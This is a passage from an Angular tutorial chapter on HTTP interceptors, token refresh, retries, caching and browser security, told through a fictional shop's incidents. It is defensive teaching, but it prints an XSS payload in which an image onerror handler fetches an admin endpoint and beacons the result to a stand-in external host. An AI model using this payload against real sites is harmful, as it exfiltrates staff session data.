---
title: Chapter 9 · HTTP, interceptors and security
track: Angular
date: 2026-12-01
summary: How a 401 storm logged out hundreds of QuickCart shoppers, and how functional interceptors, the fetch backend, single-flight token refresh, correlation IDs, safe retries, caching, sanitisation, CSP, Trusted Types, XSRF and the BFF pattern fixed it in Angular 22.
---

Every dashboard is green. And QuickCart's most loyal customers are being logged out of their accounts, one after the other. After this chapter you can explain how both can be true at the same time. You can also follow one request to the server and back, say what may be sent twice, and choose a safe place for login tokens.

## Learning objectives

After reading this page, you'll be able to:

- Explain what an interceptor does and why order matters
- Refresh a login token once, even when many requests fail
- Retry only requests that are safe to repeat
- Explain how Angular protects against XSS and CSRF
- Choose a safe place for login tokens

## In short

Every QuickCart screen talks to the backend through `HttpClient`. In year 3, this becomes dangerous:

- tokens (login passes) expire while requests are running;
- mobile networks drop;
- errors arrive with no name;
- attackers test seller content and the Admin app, which logs in with cookies.

Modern Angular gives you one place to handle all of it. This is a short chain of **functional interceptors** around a **fetch-based backend**. **`HttpContextToken`** carries settings for each request. Around it is Angular's built-in security: escaping, sanitisation, XSRF support, CSP nonces and Trusted Types.

This chapter builds QuickCart's production chain. It also explains why the safest token is one that the browser never sees.

## Words you need

| Word | Simple meaning |
|---|---|
| Interceptor | A function that every request and response passes through |
| Access token | A short-lived pass that proves who you are |
| Refresh token | A pass used to get a new access token |
| Single-flight | Only one copy of a job runs; the others wait for it |
| Trace ID | One ID that follows a request through all systems |
| Idempotent | Safe to repeat; twice gives the same result as once |
| Cache | A saved copy of an answer |
| XSS | An attacker's script running on your page |
| Sanitise | Remove the dangerous parts of HTML |
| CSP | A browser rule list for what a page may load and run |
| CSRF / XSRF | Another site makes your browser send a request |
| BFF | A server made for one frontend that keeps the tokens |
| CORS | The server's rules for requests from other websites |

> **Go deeper:** the [Security and Identity track](#sec-story) covers this chapter's security parts in full. See the [BFF and token-handler pattern](#sec-oauth-flows/h-the-bff-and-token-handler-pattern-tokens-never-reach-the-browser) and [CSRF and SameSite](#sec-owasp-web-api/h-6-csrf-and-samesite-requests-the-user-never-meant). Also see [how to validate a JWT](#sec-tokens).

## The crisis

The week begins with a release that everybody likes. It ends with five lines on a whiteboard.

### Monday 09:00, year 3: the 401 storm

It is Monday, 09:17. The support queue makes a sound, then another, and by 09:30 it does not stop. A support agent leans over the desk wall: "Is the site logging people out on purpose?" Every dashboard is green.

But the feature that everybody was proud of at breakfast is silently signing QuickCart's most loyal customers out of their own accounts.

**08:45.** The Storefront team releases **My QuickCart**, an account dashboard. When it loads, it sends **14 requests at the same time**: profile, addresses, orders, wishlist, loyalty points, coupons and more.

**09:00.** Access tokens live for 15 minutes. Last month, the identity team turned on **refresh token rotation with reuse detection**, which is good practice. Each refresh token works only once. If a used one comes back, the server assumes it was stolen and ends the session.

**09:17.** The first support ticket: *"Your site keeps logging me out."* By 11:00 there are **380**.

**09:40.** Suresh, the SRE lead, posts a graph. `POST /auth/refresh` is at **14 times** its normal rate, and **38%** of calls fail with `400 invalid_grant`. Vivek, who owns the APIs and the BFF, finds one shopper's log:

```plaintext
09:15:02.110  GET  /api/me/orders   401   access token expired   (13 more 401s follow)
09:15:02.140  POST /auth/refresh    200   refresh token RT1 rotated to RT2
09:15:02.141  POST /auth/refresh    400   RT1 already used: session revoked   (12 more)
09:15:02.300  shopper signed out
```

"Every request does its own refresh," Vivek says. "The first one wins. The other thirteen look exactly like a thief using a stolen token again."

Pooja, who leads the Storefront team, opens the interceptor that Amit wrote in the launch month:

```ts
// auth.interceptor.ts, launch month (simplified)
@Injectable()
export class AuthInterceptor implements HttpInterceptor {
  constructor(private auth: AuthService) {}
  intercept(req: HttpRequest<any>, next: HttpHandler): Observable<HttpEvent<any>> {
    const token = localStorage.getItem('access_token');          // readable by any script
    return next.handle(req.clone({ setHeaders: { Authorization: `Bearer ${token}` } })).pipe(
      catchError((err) => err.status === 401
        ? this.auth.refresh().pipe(                              // every 401 refreshes on its own
            switchMap((t) => next.handle(req.clone({ setHeaders: { Authorization: `Bearer ${t}` } }))))
        : throwError(() => err)),
    );
  }
}
```

With one request at a time, it works. With fourteen at once, they all rush together. On Radha's phone it is worse.

She is a shopper in the APAC (Asia and Pacific) test group with a cheap Android phone and weak data. Her 401 errors (not logged in) arrive slowly over four seconds. So some refreshes start *after* others have finished.

### 11:40: "Something went wrong"

Geeta opens her order **QC-20417** and sees *"Something went wrong. Please try again."* Her screenshot has no time and no reference number. In that hour, there are **11,000 errors** on `GET /api/orders/{id}`.

"Which one is Geeta's?" Nobody knows. The Storefront never sends a `traceparent` header (the tracking ID), and the pop-up message throws away the response body that holds a `traceId`.

### 14:15: Radha's train

Data from real users shows that **7%** of API calls from cheap phones in the APAC test group end with status `0`: the connection dropped. Product pages show an empty grid. By 14:40, Rohan, the keen junior developer, has a pull request that adds `retry(3)` to every request.

Pooja reviews it kindly: "Good idea. But 'every request' includes `POST /api/orders`." Anjali, the payments lead, reads over her shoulder. "If the app retries a payment that I did not ask it to retry, we will have a long talk."

### 16:30: the seller description

A security researcher opens a seller account. Their product description contains:

```html
<p>Great headphones!</p>
<img src="x" onerror="fetch('/api/admin/me').then(r => r.text()).then(t => navigator.sendBeacon('https://researcher.example/c', t))">
```

On the Storefront, Angular's sanitiser removes `onerror`. But the **listing review** screen in Admin uses a preview widget from another company. It writes the description straight into `element.innerHTML`.

The attack code runs in a support agent's browser and sends the agent's profile to the attacker. The `HttpOnly` cookie was not stolen. "It did not need the cookie," Pooja says. "It *was* the agent."

### Friday: the pentest report

This is one **High** finding from a paid security test: *CSRF on `POST /api/refunds`.* Admin's session cookie was set to `SameSite=None` for an embedded reporting frame. And an old endpoint accepts form posts with no anti-forgery check.

A hidden form on *any* website can refund an order while an agent is signed in. "In theory," says Vivek. "I do not accept theory when refunds are involved," says Anjali.

### The whiteboard

Meera, the CTO, writes five lines (*logouts, errors we cannot trace, weak networks, XSS, CSRF*) and asks: "What does it cost, and what happens at 3 a.m.?"

"One chain and a few rules," you say. "Every request already goes through one place. We make that place smart. One token refresh at a time, a trace ID on every call, retries only where safe, and errors with a reference number. Then the rules. Angular sanitises and nobody switches it off, and the server sanitises too. CSP and Trusted Types protect us as a second layer, and Admin gets XSRF tokens. Later, tokens move into a BFF. It takes about a week. And at 3 a.m., Suresh gets a trace ID and not a screenshot."

> **Small test:** In the meeting, someone suggests a quick fix: "Make access tokens live 24 hours instead of 15 minutes. Fewer expiries, fewer storms." What do you gain, and what does it cost?

<details><summary>Answer</summary>

It only delays the storm. Fourteen 401 errors at the same time still race at hour 24, just less often. Meanwhile, a stolen access token works for a day instead of 15 minutes, and access tokens usually cannot be cancelled before they expire. Fix the rush with single-flight refresh, and keep tokens short-lived.

</details>

## How it works in plain English

We follow one request from the screen to the server and back. Then we ask who else could use it.

> [!WARNING]
> Never trust seller or user content. Bypassing the sanitiser for it can run an attacker's script.

### `HttpClient`: a typed post office

`HttpClient` is like a post office counter. You hand over a letter and get a tracking slip, an `Observable`. Remember:

- **Nothing is sent until someone subscribes.**
- **Every subscription sends it again** (this is exactly how `retry` works).
- **The type is a promise, not a check.** `http.get<Product>(url)` tells the compiler "trust me". If Vivek renames `price`, your code still compiles and shows `undefined`. At important boundaries, check the data. `httpResource` has a `parse` option that works well with Zod.
- **`HttpParams` cannot be changed** (`params.set()` returns a new object).
- Angular 22.3 added `HttpClient.query()` for the new HTTP `QUERY` method, a safe request that can carry a body.

"I only renamed one field," Vivek says. "And your build was green."

"The compiler believed what I had written," Rohan says. "Nobody asked your server."

**A worked example: the rename that compiled.** On a Tuesday, Vivek renames `price` to `unitPrice` in the product data object. The Storefront still declares `http.get<Product>(url)` with `price: number`. The build passes, because the compiler only compared your *declaration* with your *template*. In production, `{{ p.price | currency }}` gets `undefined`, and the currency pipe shows an empty string. There is no error and no NaN, just a product box with no price. A `parse` function where the data enters (or a contract test, [Chapter 14](#ng-testing/h-contract-tests-with-the-net-api)) turns this silent gap into a clear error on the day Vivek's change arrives.

> **Limits:** `HttpClient` moves data and tells the compiler what shape you expect. By itself, it does not check, cache, retry or log in. You add each of these, in the chain or where you make the call.

**Special cases:**

- **Two subscribers, two requests.** A template with two `async` pipes on the same observable sends the request twice. Share it, or read it once into a signal with `toSignal` or `httpResource`.
- **`params.set()` without storing the result** does nothing, because `HttpParams` cannot be changed. The request silently goes without the filter. Always write `params = params.set(...)`.

### The backend: fetch is the default in v22

Under the counter is the **backend**, the part that talks to the network. **In Angular 22, `FetchBackend` is the default.** So server-side rendering on Node does not need to imitate XHR, and `withFetch()` is **deprecated** (delete it).

Fetch cannot report *upload* progress. So if you need a progress bar, switch back to XHR with `withXhr()` (shape only; check the HTTP guide for your version).

```text
your code -> HttpClient -> interceptor chain
          -> FetchBackend -> network
```

**One exception to know:** sellers upload images in Admin and need a progress bar, so that one app switches back to XHR with `withXhr()`. The Storefront never uploads, so it stays on fetch. If your monitoring tool only watches XHR, check it after the switch (see the war stories below).

### Interceptors: security lanes at the airport

An interceptor is a function that every request goes through on the way out, and every response goes through on the way back. Think of airport security: passengers go through lane 1, 2, 3, then get on the plane. When they come home, they go through the lanes **in reverse**. A lane can:

- stamp the passenger (add a header);
- send them back early (return a saved response);
- send them through again (retry);
- change their boarding pass and send them again (refresh a token).

But a retry only sends the passenger back through the lanes *after* the retry lane, not the whole airport. This is exactly why the order in the array matters.

```ts
export const helloInterceptor: HttpInterceptorFn = (req, next) =>
  next(req.clone({ setHeaders: { 'X-Client': 'storefront' } }));   // requests are immutable: clone
```

The interceptor runs in an **injection context**, so call `inject()` at the top of the function, never in later callbacks. Register the chain once with `provideHttpClient(withInterceptors([...]))`:

```mermaid
sequenceDiagram
  participant API as ProductApi
  participant C as correlation
  participant E as error
  participant K as cache
  participant R as retry
  participant A as auth
  participant B as FetchBackend
  API->>C: GET product
  C->>E: plus traceparent
  E->>K: unchanged
  K->>R: cache miss
  R->>A: attempt 1 with timeout
  A->>B: plus Bearer token
  B-->>A: 200 response
  A-->>R: response
  R-->>K: response
  K-->>E: stored for 30 s
  E-->>C: response
  C-->>API: typed body
```

> **Key idea:** The order in the array is the order on the way out. So the **first** interceptor sees the request first and the response **last**. Put things that wrap everything first (tracking ID, error handling). Put things done on each try last, closest to the network (auth, the login header).

> **Small test:** Rohan changes the order to `[authInterceptor, retryInterceptor]`. A request gets a 503, and while it waits to retry, another request refreshes the token. What goes wrong?

<details><summary>Answer</summary>

With auth *outside* retry, auth adds the token once, and retry sends that same request again. So the retry carries the **old, expired token** and gets a 401. With retry outside auth, every try goes through auth again and uses the current token.

</details>

> **Limits:** interceptors only see traffic that goes through `HttpClient`. A direct `fetch()` call, an `<img src>`, the network code of another company's library and the requests of a service worker all skip the chain. For example, a map widget from another company loads its pictures without your trace ID. So "every request gets a trace ID and a token" really means "every `HttpClient` request does".

**Special cases:**

- **`inject()` inside a callback** (in `catchError` or `switchMap`) throws an error, because the injection context has ended. Inject at the top of the function and use the saved result inside.
- **A second `provideHttpClient()`** in the `providers` of a lazy route creates a separate `HttpClient` with **none** of the root's interceptors. Requests from that route skip auth and tracking. If you really need a child client, add `withRequestsMadeViaParent()` there. It is better not to provide it twice.

> **Old vs new:** Class interceptors implement `HttpInterceptor` and are registered with `HTTP_INTERCEPTORS` and `HttpClientModule` (deprecated since v18). Their order came from the position of the providers, which could be spread across modules. `withInterceptorsFromDi()` keeps old ones working while you move over.

### `HttpContextToken`: sticky notes on the envelope

Some requests need special treatment: "do not cache this", "I will handle errors myself", "this *is* the refresh call". A fake header would be sent to the server. Instead, attach **typed sticky notes that never leave the browser**:

```ts
export const SILENT_ERRORS = new HttpContextToken<boolean>(() => false);   // typed, with a default
http.get<Coupon>('/api/coupons/WELCOME10', { context: new HttpContext().set(SILENT_ERRORS, true) });
// in an interceptor:  if (req.context.get(SILENT_ERRORS)) { ... }
```

The context **can be changed and is shared** with copies of the request. So one interceptor can leave a note for another. QuickCart's tracking interceptor writes the trace ID on the way out, and the error interceptor reads it when an error comes back. For example, the coupon field says "unknown code" by itself, so its request carries the note "silent errors".

> **Limits:** a context token can change what *your* interceptors do and nothing else. If the server must behave differently (a different API version, a test run), use a real header or query parameter, written in the API contract.

**One exception to know: retries share the note.** The context goes with each copy, so every retry sees the same values. That is what you want for `TRACE_ID`. It is a trap if an interceptor writes a counter there and expects a new one for each try.

### Single-flight token refresh: one person goes to the key cutter

The office door code changes at 9:00. Fourteen workers each phone security for the new code. Security sees fourteen calls for one badge and locks it. The fix: **the first person phones, everyone else waits, and the new code is shared.**
In code, keep *one* running refresh observable and give it to everyone who asks:

```mermaid
sequenceDiagram
  participant R1 as Request 1
  participant RN as Requests 2 to 14
  participant A as authInterceptor
  participant S as AuthSession
  participant T as BFF token endpoint
  R1->>A: 401
  A->>S: refresh
  S->>T: POST /auth/refresh
  RN->>A: 13 more 401s
  A->>S: refresh
  S-->>A: the same in-flight refresh
  T-->>S: new access token
  S-->>A: token for all 14 waiters
  A->>A: replay all 14 with the new token
```

Three details make it ready for production:

1. **Late answers.** On Radha's network, a request sent with the *old* token can return 401 *after* the refresh has finished. If the token it was sent with is not the current one, send it again with the current one. Do not refresh again.
2. **If the refresh fails**, the session is over. Delete the token and pass the *original* 401 on, so the error interceptor sends the shopper to sign in.
3. **No loops.** The repeated request goes to `next()`, *below* the auth interceptor, so it never goes through it again.

Add **early refresh** one minute before the token expires, so most users never see a 401.

This is the dashboard load from 09:15:02, before and after the fix:

| | Launch-month interceptor | Single-flight refresh |
|---|---|---|
| 401s from the 14 parallel calls | 14 | 14 |
| `POST /auth/refresh` calls | 14 | **1** |
| Refreshes rejected as token reuse | 13, and the session is revoked | 0 |
| Repeated API calls | 1 | 14, all with the new token |
| What the shopper sees | Signed out | A dashboard that is slightly slower than usual |

"So thirteen requests now do nothing?" Rohan asks.

"They wait for one answer," Pooja says. "Then all fourteen go out again, with the same new pass."

The office has one front desk. But a browser has as many as the shopper has **tabs**. Each tab has its own memory, so each tab runs its own single flight.

```mermaid
sequenceDiagram
  participant T1 as Tab 1
  participant T2 as Tab 2
  participant AU as Auth endpoint
  Note over T1,T2: both tabs share one HttpOnly refresh cookie, RT1
  T1->>AU: refresh with RT1
  T2->>AU: refresh with RT1, a few ms later
  AU-->>T1: new access token, cookie rotated to RT2
  AU-->>T2: 400 invalid_grant, RT1 reused, session revoked
  Note over T1,T2: both tabs are signed out
```

> **Limits:** single-flight refresh works inside one JavaScript environment: one tab, one worker. It does not coordinate tabs, and it does not fix a refresh endpoint that is down. Behind a BFF, you do not need it at all.

**Special cases:**

- **Several tabs.** Coordinate across tabs with the Web Locks API (`navigator.locks.request('qc-refresh', ...)`) or a `BroadcastChannel`, so one tab refreshes and the others read the result. Some identity providers also allow a short time in which a just-used refresh token works again. Check yours. The BFF removes the problem completely.
- **A laptop that was asleep.** Timers stop during sleep, so the early refresh runs late, after the token has expired. The 401 path handles this. That is why you need both.

> **Small test:** Radha opens My QuickCart in two tabs on her phone and leaves both for twenty minutes. Both early refresh timers run within a second of each other. With the code in this chapter, what happens, and what is the smallest fix?

<details><summary>Answer</summary>

Each tab has its own `AuthSession`, so both send a refresh with the same cookie. The first one changes the token. The second looks like a stolen token used again, and reuse detection signs Radha out of both tabs.

The smallest fix: take a Web Lock, then check again whether another tab has already refreshed before you call the endpoint. The lasting fix is the BFF.

</details>

> **Watch out!** The refresh call goes through your interceptors too. Mark it with a `SKIP_AUTH` context token. If not, auth adds an expired token to the request that is meant to replace it.

### Errors that explain themselves: ProblemDetails

ASP.NET Core describes errors in a standard shape called **Problem Details** (RFC 9457, which replaced RFC 7807), sent as `application/problem+json`. It does this after Vivek adds `builder.Services.AddProblemDetails()`:

```json
{ "title": "Order temporarily unavailable", "status": 503, "detail": "We couldn't load this order right now.",
  "traceId": "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01" }
```

Validation errors add an `errors` dictionary, which [Chapter 8](#ng-forms) puts onto form fields. QuickCart's error interceptor turns *every* failure into one `ApiError` object. It has a `kind` that the screen can switch on (`offline`, `timeout`, `validation`, `unauthenticated`, `server` and so on) plus a trace ID.

In recent ASP.NET Core versions, `traceId` holds the full W3C ID. The 32 hex characters in the middle are the **trace ID**, which Application Insights stores as `operation_Id`. Show the first eight to the user ("Ref 4BF92F35"), and support finds the server trace in seconds.

**The everyday example:** a hospital wristband. A patient cannot explain their whole medical history, but anyone can read the band and find the right file. "Something went wrong" is like a patient with no band.

**Special cases:**

- **Errors that are not Problem Details.** A gateway or load balancer in front of the API may answer a `502` with its own HTML page. Then `err.error` is a string. So `toApiError` keeps the **browser's** trace ID, which still finds the request in the logs if the gateway passed on `traceparent`.
- **Blob and text responses.** For a request with `responseType: 'blob'`, the error body arrives as a `Blob` too. Read it with `await err.error.text()` and parse it yourself before you convert it.

> **Limits:** customers see the `detail` text, so it must never contain stack traces (code error details), SQL or internal server names. ASP.NET Core only adds error details in development. Check that your production settings really are production settings.

### Correlation IDs: a passport stamp from the browser

The [observability chapter](#services-observability) shows how the W3C **`traceparent`** header carries one trace ID through every backend service. QuickCart's missing step was the browser. If the Storefront starts the trace, the ID exists *before* the request leaves the phone. So even a request that never reaches the server has an ID.

```plaintext
traceparent: 00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01
             version  trace ID: same for the whole journey   parent span ID   01 = sampled
```

Why not your own `X-Correlation-ID` header? Application Insights, OpenTelemetry and API Management understand `traceparent` by default and build a tree of steps from it. A custom header is just one ID that you must teach every service to read. There are two rules:

- **Send it only to your own URLs.** To other URLs, it leaks IDs. Also, a custom header on a call to another origin causes a CORS preflight (an extra check request).
- **One owner.** If the Application Insights JavaScript library also adds tracking headers, choose one and check the network tab. [Chapter 16](#ng-azure-deploy) sets up the library.

Support can now run `union requests, dependencies, exceptions | where operation_Id == "4bf92f35..."` and see Geeta's whole journey.

**One exception to know: the "sampled" flag is a request.** The browser sends `01`, which means "record this". Many backends use a sampler that follows the parent's choice. So every trace started in the browser may be kept in full. If your logging costs jump after this change, check the sampler settings.

This is that journey from start to end, from the failed call to the support search:

```mermaid
sequenceDiagram
  participant SF as Storefront
  participant OA as Orders API
  participant AI as Application Insights
  participant SU as Support
  Note over SF: correlationInterceptor starts trace 4bf92f35
  SF->>OA: GET /api/orders/QC-20417 with traceparent
  OA->>AI: request and exception stored under operation_Id 4bf92f35
  OA-->>SF: 503 problem+json with the same traceId
  SF->>SF: errorInterceptor maps it to an ApiError of kind server
  Note over SF: Geeta sees Ref 4BF92F35 in the toast
  SU->>AI: query where operation_Id is 4bf92f35
  AI-->>SU: every request, dependency and exception in her journey
```

### Retries, backoff and jitter: knocking politely

A retry turns most of Radha's dropped connections into a short pause, if you follow four rules:

1. **Retry only what is safe to repeat.** `GET`, `HEAD` and `OPTIONS` are *idempotent*: doing them twice equals doing them once. `POST /api/orders` is not. A write that must be retried needs an **idempotency key** so that the server can remove duplicates ([Messaging Chapter 2](#messaging-delivery)).
2. **Retry only failures that may succeed next time**: status `0`, `408`, `429`, `502`, `503`, `504` and timeouts. A `400` fails every time, and a `500` is usually a bug.
3. **Wait longer each time, with jitter**: choose a *random* delay up to a growing limit. Without jitter, ten thousand phones that failed together retry in the same millisecond, which is called the **thundering herd**. Respect `Retry-After`.
4. **Retry in one layer only.** Three layers that each try three times turn one tap into 27 calls ([Services Chapter 5](#services-resilience), [System Design: resilience](#sd-resilience)).

```text
attempt 1  x 503       -> wait 0..300 ms
attempt 2  x status 0  -> wait 0..600 ms
attempt 3  ok
```

These are the same rules, as the decision that QuickCart's retry interceptor makes on every failure:

```mermaid
flowchart TB
  f1["A request fails"] --> q1{"Idempotent method?<br/>GET, HEAD or OPTIONS"}
  q1 -->|"no"| x1["Pass the error up<br/>writes are never retried here"]
  q1 -->|"yes"| q2{"Transient failure?<br/>status 0, 408, 429, 502, 503, 504<br/>or a timeout"}
  q2 -->|"no"| x2["Pass the error up<br/>a 400 fails forever"]
  q2 -->|"yes"| q3{"Attempts left?"}
  q3 -->|"no"| x3["Pass the last error up"]
  q3 -->|"yes"| w1["Wait for Retry-After, or a random delay<br/>up to a doubling ceiling, capped at 5 s"]
  w1 --> r1["Send again<br/>auth stamps the newest token"]
  r1 -->|"fails again"| q2
```

In the APAC test group, two retries with full jitter reduced visible failures on cheap phones from **7%** to about **0.4%**. The same interceptor adds a **timeout** for each try with the RxJS `timeout` operator, because a request that hangs is worse than one that fails. (Recent versions also accept a `timeout` option on the request; check the API for yours.)

**A worked example: why 0.4% and not 0.03%.** Suppose every try failed by itself with a 7% chance. Then three tries would all fail only this often:

0.07 × 0.07 × 0.07 ≈ 0.03% of the time.

QuickCart measured about **0.4%**, more than ten times worse. The reason is that failures **come in groups**. When Radha's train goes into a tunnel, the first try and both retries, all within about a second, fail together.

Retries help with short problems, not with a tunnel. That is why the product page also shows a "Try again" button and does not retry for ever.

> **Limits:** retries in the browser add load exactly when the server can least handle it. With two retries, an outage turns every shopper's request into three. So the server still needs its own retry limits and rate limits ([Design Patterns: retry with backoff and jitter](#dp-resilience/h-pattern-retry-with-exponential-backoff-and-jitter)). And a retry never makes an unsafe write safe.

**Special cases:**

- **Status `0` is not always the network.** A CORS rejection, an ad blocker or blocked mixed content also appear as status `0`. Retrying them just wastes three tries.
- **A long `Retry-After`.** If the server says "come back in 120 seconds", a call that a user is waiting for should not come back after 5. QuickCart's interceptor gives up and does not retry early, and the error interceptor shows its usual message with a reference.
- **Writes that must survive a dropped connection,** like placing an order, need an idempotency key and a server that remembers it ([Services: how an idempotency key works](#services-resilience/h-how-an-idempotency-key-works)). Then retry on purpose where you make the call, not in this interceptor.

> **Watch out!** `HttpClient` sends a "sent" event before the response. So `timeout(10_000)` measures the *quiet time* between events, not the total time. For JSON calls, these are the same. For long downloads, each progress event starts the clock again.

### Caching, and the SSR transfer cache

When five widgets ask for the same category list within a second, you need one call, not five. QuickCart's **caching interceptor** keeps successful `GET`s for a short time (TTL, time to live) and shares requests that are *still running*.

It is **turned on for each request** with a `CACHE_TTL_MS` token. A successful write deletes the saved reads of the same resource group. Do not cache:

- checkout prices or stock (old data is wrong);
- personal data on shared machines (Pankaj, an operations manager, runs Admin on a shared warehouse PC ten hours a day, so delete it on sign-out);
- responses that differ by a header that the cache key ignores, such as `Accept-Language`.

For everything else, HTTP caching with `Cache-Control` and `ETag` is free and shared across tabs ([System Design: caching](#sd-caching)).

**A worked example.** On a category page, five widgets ask for `/api/catalog/categories` within one second. The first request goes to the network, the next four wait for it, and for 30 seconds memory answers. When an admin renames a category with a `PATCH` to `/api/catalog/categories/42`, its success deletes every saved `/api/catalog...` read.

"I've renamed it, and my phone still shows the old name," Divya says.

"Your phone has its own memory," Pooja says. "It forgets after 30 seconds. Then it asks again."

**Special cases:**

- **A read that finishes after a write.** A `GET` may already be running when the `PATCH` succeeds. It can finish later and store the old data for another 30 seconds. Where this matters, keep a version number for each group. Refuse to store a response that started before the last delete.
- **Memory in long sessions.** Pankaj's Admin tab stays open for ten hours. That is why `HttpCache` keeps at most 200 entries and removes the oldest.

> **Limits:** this cache lives in the memory of one tab. It does not survive a reload, is not shared across tabs and does not replace HTTP caching or a CDN. It exists to stop one page from asking the same question five times.

When the server draws a product page ([Chapter 12](#ng-ssr)), it calls the product API. Without help, the browser would call it again during hydration. The **HTTP transfer cache** is part of `provideClientHydration()` and is set with `withHttpTransferCacheOptions(...)`.

It puts the server's responses inside the HTML and uses them to answer the browser's identical requests. For example, the server has already asked for the headphones, so the phone finds the answer inside the page. By default it caches `GET` and `HEAD` and skips requests with an `Authorization` header. A single request can turn it off with `transferCache: false`.

> **Watch out!** The transfer cache puts response data *inside your HTML*. If Azure Front Door (a CDN) caches that HTML, every visitor gets the same data. Filter out `/api/me` and `/api/cart` on any page that a CDN may cache.

For reads inside a component, `httpResource` (stable in v22) loads again when its signals change, cancels old requests and gives `value()`, `isLoading()`, `error()` and `reload()` ([Chapter 6](#ng-rxjs)). It uses `HttpClient`, so **every interceptor here still applies**. Use it for `GET`s, and call `HttpClient` directly for writes.

### Angular's XSS shield: escaping and sanitisation

**Cross-site scripting (XSS)** means an attacker's script runs on your page with your user's permissions. Angular's rule: **every value is untrusted until proven safe.** Interpolation (`{{ }}`) always escapes, so `{{ description }}` shows `<img onerror=...>` as harmless text. Values bound to dangerous properties are sanitised according to their **security context** (the kind of place they go):

| Context | Example binding | What Angular does |
|---|---|---|
| **HTML** | `[innerHTML]` | Keeps safe markup; strips scripts, event handlers, `javascript:` URLs |
| **Style** | `[style.background-image]` | Treated as CSS, the lowest-risk context in modern browsers |
| **URL** | `[href]`, `[src]` on an `img` | Neutralises `javascript:` URLs with an `unsafe:` prefix |
| **Resource URL** | `[src]` on an `iframe` or `script` | Cannot be cleaned, so untrusted values are refused with an error |

Templates are code, so never build one from user input. Some APIs **skip Angular completely**: `nativeElement.innerHTML = ...`, `Renderer2.setProperty(el, 'innerHTML', ...)`, `document.write`, and widgets from other companies that do the same. That is exactly how the Admin hole happened.

"So the sanitiser failed?" Meera asks.

"No," you say. "It never saw that text. The widget went around it."

**The everyday example:** a museum lets visitors pin notes on a public board. Angular is the guard who reads each note and removes anything that could act and not just be read. The Admin preview widget was a side door where notes went straight onto the board.

This is the seller description from 16:30, through each path:

| Path | What happens to `<img src="x" onerror="...">` | Result |
|---|---|---|
| `{{ description }}` | Escaped: shown as literal text | Ugly but safe |
| `[innerHTML]="description"` | Sanitised: the `img` stays, `onerror` is removed | Safe |
| The widget's `element.innerHTML = description` | Written raw; the browser runs `onerror` | The agent's session is used |

**One exception to know: removed markup surprises sellers.** The sanitiser removes things that it cannot prove safe, including inline `style` attributes, and writes a warning in development. If sellers complain that colours disappear, give them a safe way to format (Markdown, or a fixed set of CSS classes), not a way around the sanitiser.

> **Limits:** Angular's sanitiser protects values that go through Angular bindings in the browser. It does not protect emails, PDFs, the mobile app, strings you build by hand on the server, or any change to the page that skips Angular.

> **Key idea:** React's `dangerouslySetInnerHTML`, Vue's `v-html` and Svelte's `{@html}` insert HTML **without** sanitising. Angular's `[innerHTML]` sanitises by default. So people who come from other frameworks sometimes switch it off when they do not need to.

### `DomSanitizer`, bypassing, and the server

`DomSanitizer.sanitize(SecurityContext.HTML, value)` cleans a value as a binding would. The `bypassSecurityTrust...` methods are different. They wrap a value in a "trust me" label, and **Angular stops checking it everywhere after that**. It is a signed permission paper, and for user content, you have signed it for an attacker ([Chapter 3](#ng-directives-pipes)). QuickCart's rules:

- never switch off the check for user content;
- do it only for values *you* built from checked parts, in one small reviewed function;
- use an ESLint `no-restricted-syntax` rule to flag `bypassSecurityTrust`.

Angular only protects Angular. The seller description is also used in emails, the mobile app and a data feed to partners. For example, an email program has never heard of Angular's sanitiser. So Vivek's API cleans it **when it is saved**, with an allow-list sanitiser. Only listed tags pass. For .NET, use a library such as HtmlSanitizer; check that it fits your needs.

New features accept Markdown instead of HTML. With two separate layers, one mistake does not become a data breach.

> **Small test:** Sellers can now attach a product video. A pull request adds: `this.url = sanitizer.bypassSecurityTrustResourceUrl('https://www.youtube-nocookie.com/embed/' + seller.videoId)`. The first part of the URL is fixed. Is it safe?

<details><summary>Answer</summary>

Not yet. `videoId` is input from the seller. A value like `x?autoplay=1&...` or one with `/../` can point the video frame somewhere else on that host, and the bypass tells Angular to stop checking.

Check first: accept only IDs that match a strict pattern (for example `^[A-Za-z0-9_-]{11}$`) and reject everything else. Build the URL in one small reviewed function that the lint rule allows. The bypass is only acceptable after the value is limited to parts you control.

</details>

### Content Security Policy and Trusted Types

A **Content Security Policy (CSP)** header is like a guest list. It tells the browser which scripts, styles and connections the page may use, so an injected `<script>` simply does not run.

```plaintext
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-R4nd0m'; style-src 'self' 'nonce-R4nd0m';
  img-src 'self' https://images.quickcart.example; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
```

A **nonce** is a random value, new for each response, that marks the inline scripts and styles that you put there. Angular adds component styles while the app runs, so it needs the nonce. Put an `ngCspNonce` attribute on the root element in `index.html` (the server fills it in), or provide the `CSP_NONCE` token.

- The **server-rendered Storefront** can do this for each response.
- The **static Admin** on Azure Static Web Apps sends the same HTML to everyone. So it uses **hashes** (fingerprints) of the known inline scripts. Recent CLI versions can create them with an `autoCsp` option under `security` in `angular.json` (check the Security guide), and the header goes in `globalHeaders` in `staticwebapp.config.json`.

Many static single-page apps accept `style-src 'unsafe-inline'`, because injected styles are much less dangerous than scripts.

**Trusted Types** goes further. The browser refuses *any* plain string in a dangerous place (`innerHTML`, `script.src`, `eval`) unless it came from a named, approved **policy**. That would have completely stopped the Admin widget problem.

Angular includes its own policies. Turn them on with `require-trusted-types-for 'script'; trusted-types angular angular#bundler`. A real bypass also needs `angular#unsafe-bypass`, so the header shows that you bypass. Check the Security guide for the current policy names.

**One exception to know: a nonce in a cached page.** A nonce only works if nobody can guess it, and it is new for each response. If Front Door caches a server-rendered product page, every visitor gets the same nonce until the cache expires. For public pages that can be cached, use hashes. Or accept the weaker protection on purpose and keep user HTML off those pages.

> **Limits:** CSP and Trusted Types are a second protection, like a seat belt and not the brakes. They limit what an injected script can do; they do not remove the injection. The sanitiser, the server cleaning and the lint rule must still work.

> **Try this yourself:** Release every new policy as `Content-Security-Policy-Report-Only` first. Problems are reported and not blocked. So you find the forgotten analytics tag *before* it breaks production.

### CSRF and XSRF tokens: the secret handshake

Admin logs in with a **session cookie**, and browsers attach cookies by themselves, *even when another site starts the request*. This is **cross-site request forgery (CSRF)**, which Angular calls XSRF.

"The agent didn't click on anything," Anjali says. "How can the refund look real?"

"The browser adds the cookie by itself," Vivek says. "So the server must ask for one more thing, and only our own page can read it."

Two layers stop it:

